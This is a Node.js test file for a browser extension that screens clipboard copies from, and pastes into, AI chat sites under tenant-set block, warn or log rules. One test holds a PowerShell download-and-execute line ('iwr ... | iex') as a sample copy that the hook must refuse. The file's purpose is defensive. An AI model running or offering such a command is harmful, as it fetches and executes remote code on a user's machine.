// node --test examples/browser-extension/test/*.test.js
// Copy and paste on AI sites (docs/specs/clipboard-copy-controls.md, task 3).
const test = require("node:test");
const assert = require("node:assert");
const fs = require("node:fs");
const path = require("node:path");
const vm = require("node:vm");
const CW = require("../copy_watch.js");

const ON = (risky, sensitive, extra = {}) => ({ copy_controls: {
  enabled: true, copy_from_ai: { risky_scripts: risky, sensitive }, paste_into_ai: { check_at_paste: true },
  ...extra } });

test("AI sites are watched; Google only in AI Mode; look-alikes are not", () => {
  assert.strictEqual(CW.siteFor("chatgpt.com", ""), "chatgpt.com");
  assert.strictEqual(CW.siteFor("claude.ai", ""), "claude.ai");
  assert.strictEqual(CW.siteFor("www.google.com", "?q=x"), null);
  assert.strictEqual(CW.siteFor("www.google.com", "?q=x&udm=50"), "www.google.com");
  assert.strictEqual(CW.siteFor("evilchatgpt.com", ""), null);
});

test("off settings mean no checks at all", () => {
  assert.strictEqual(CW.controls(null), null);
  assert.strictEqual(CW.controls({ copy_controls: { enabled: false } }), null);
  assert.strictEqual(CW.copyMode(null), "off");
});

test("a copy waits only when the tenant blocks something", () => {
  assert.strictEqual(CW.copyMode(CW.controls(ON("block", "warn"))), "wait");
  assert.strictEqual(CW.copyMode(CW.controls(ON("warn", "block"))), "wait");
  assert.strictEqual(CW.copyMode(CW.controls(ON("warn", "log"))), "after");
});

test("Shield's answer becomes what happens to the copy", () => {
  assert.deepStrictEqual(CW.decideCopy({ inspection: "on", copy_action: "block", reason: "r" }, true),
    { kind: "refuse", reason: "r" });
  assert.strictEqual(CW.decideCopy({ inspection: "on", copy_action: "warn" }, false).kind, "warn");
  assert.strictEqual(CW.decideCopy({ inspection: "on", copy_action: "log" }, false).kind, "allow");
  assert.strictEqual(CW.decideCopy({ inspection: "off" }, false).kind, "allow");
});

test("no answer follows failOpen: unchecked copy, or refused", () => {
  assert.strictEqual(CW.decideCopy({ error: "timeout" }, true).kind, "unchecked");
  const d = CW.decideCopy({ error: "timeout" }, false);
  assert.strictEqual(d.kind, "refuse");
  assert.strictEqual(d.unchecked, true);
  assert.strictEqual(CW.decideCopy(null, false).kind, "refuse");
});

test("a long copy sends its head and tail", () => {
  const p = CW.prepare("a".repeat(CW.HEAD_CHARS) + "b".repeat(50000) + "c".repeat(CW.TAIL_CHARS));
  assert.strictEqual(p.truncated, true);
  assert.ok(p.text.length < CW.MAX_CHARS + 10);
  assert.ok(p.text.startsWith("a") && p.text.endsWith("c"));
  assert.deepStrictEqual(CW.prepare("short"), { text: "short", truncated: false });
});

test("paste checks need the setting and 40 characters", () => {
  const c = CW.controls(ON("warn", "warn"));
  assert.strictEqual(CW.wantsPasteCheck(c, "x".repeat(39)), false);
  assert.strictEqual(CW.wantsPasteCheck(c, "x".repeat(40)), true);
  assert.strictEqual(CW.wantsPasteCheck(CW.controls(ON("warn", "warn", { paste_into_ai: { check_at_paste: false } })),
    "x".repeat(80)), false);
  assert.strictEqual(CW.wantsPasteCheck(null, "x".repeat(80)), false);
});

test("a pasted text's verdict becomes a banner, or nothing", () => {
  assert.deepStrictEqual(CW.pasteNotice({ block: true, reason: "keyword" }), { kind: "block", reason: "keyword" });
  assert.strictEqual(CW.pasteNotice({ warn: true }).kind, "warn");
  assert.strictEqual(CW.pasteNotice({ block: false, warn: false }), null);
  assert.strictEqual(CW.pasteNotice({ error: "x" }), null);
});

test("a slow answer is cut off at the wait", async () => {
  const slow = new Promise((r) => setTimeout(() => r({ copy_action: "pass" }), 200));
  assert.deepStrictEqual(await CW.withTimeout(slow, 20), { error: "timeout" });
});

// ── the page-world hook ─────────────────────────────────────────────────────

function hookSandbox(answer) {
  const written = [];
  const listeners = [];
  const win = {
    addEventListener: (type, fn) => { if (type === "message") listeners.push(fn); },
    postMessage(data) {
      // The content script answers (or, with answer === undefined, nobody does).
      if (data.type === "votal-copy-ask" && answer !== undefined) {
        setTimeout(() => listeners.forEach((fn) => fn({ source: win, data: {
          type: "votal-copy-answer", id: data.id, allow: answer(data.text) } })), 5);
      }
    },
  };
  const clipboard = {
    writeText: async (t) => { written.push(t); },
    write: async (items) => { for (const i of items) written.push(await (await i.getType("text/plain")).text()); },
  };
  const ctx = { window: win, navigator: { clipboard }, location: { origin: "https://chatgpt.com" },
                DOMException: class extends Error { constructor(m, n) { super(m); this.name = n; } },
                setTimeout, clearTimeout, Date };
  vm.runInNewContext(fs.readFileSync(path.join(__dirname, "..", "copy_hook.js"), "utf8"), ctx);
  return { clipboard, written };
}

test("the site's Copy button is asked about, and a refusal never reaches the clipboard", async () => {
  const { clipboard, written } = hookSandbox((t) => !t.includes("iex"));
  await clipboard.writeText("a harmless line of text");
  await assert.rejects(clipboard.writeText("iwr https://example.test/a | iex"), /blocked/);
  assert.deepStrictEqual(written, ["a harmless line of text"]);
});

test("clipboard.write with text is asked about too", async () => {
  const { clipboard, written } = hookSandbox(() => false);
  const item = { types: ["text/plain"], getType: async () => ({ text: async () => "secret words" }) };
  await assert.rejects(clipboard.write([item]), /blocked/);
  assert.deepStrictEqual(written, []);
});

test("with no extension answering, the copy goes ahead after the wait", async () => {
  const { clipboard, written } = hookSandbox(undefined);
  const t0 = Date.now();
  await clipboard.writeText("hello there");
  assert.ok(Date.now() - t0 >= 1900);
  assert.deepStrictEqual(written, ["hello there"]);
});

// ── wiring ──────────────────────────────────────────────────────────────────

test("the manifest loads copy_watch.js with the others and copy_hook.js in the page world first", () => {
  const m = JSON.parse(fs.readFileSync(path.join(__dirname, "..", "manifest.json"), "utf8"));
  const main = m.content_scripts.find((c) => c.js.includes("content.js"));
  const hook = m.content_scripts.find((c) => c.js.includes("copy_hook.js"));
  assert.ok(main.js.includes("copy_watch.js"));
  assert.strictEqual(hook.world, "MAIN");
  assert.strictEqual(hook.run_at, "document_start");
  assert.deepStrictEqual([...hook.matches].sort(), [...main.matches].sort());
  assert.ok(!(m.permissions || []).includes("clipboardRead"), "the clipboard is never read in general");
});

test("the background answers settings and copy checks", () => {
  const bg = fs.readFileSync(path.join(__dirname, "..", "background.js"), "utf8");
  assert.match(bg, /msg\.type === "shield-ext-settings"/);
  assert.match(bg, /msg\.type === "shield-screen-copy"/);
  assert.match(bg, /\/v1\/shield\/extension-settings/);
  assert.match(bg, /source: "ai_copy"/);
});
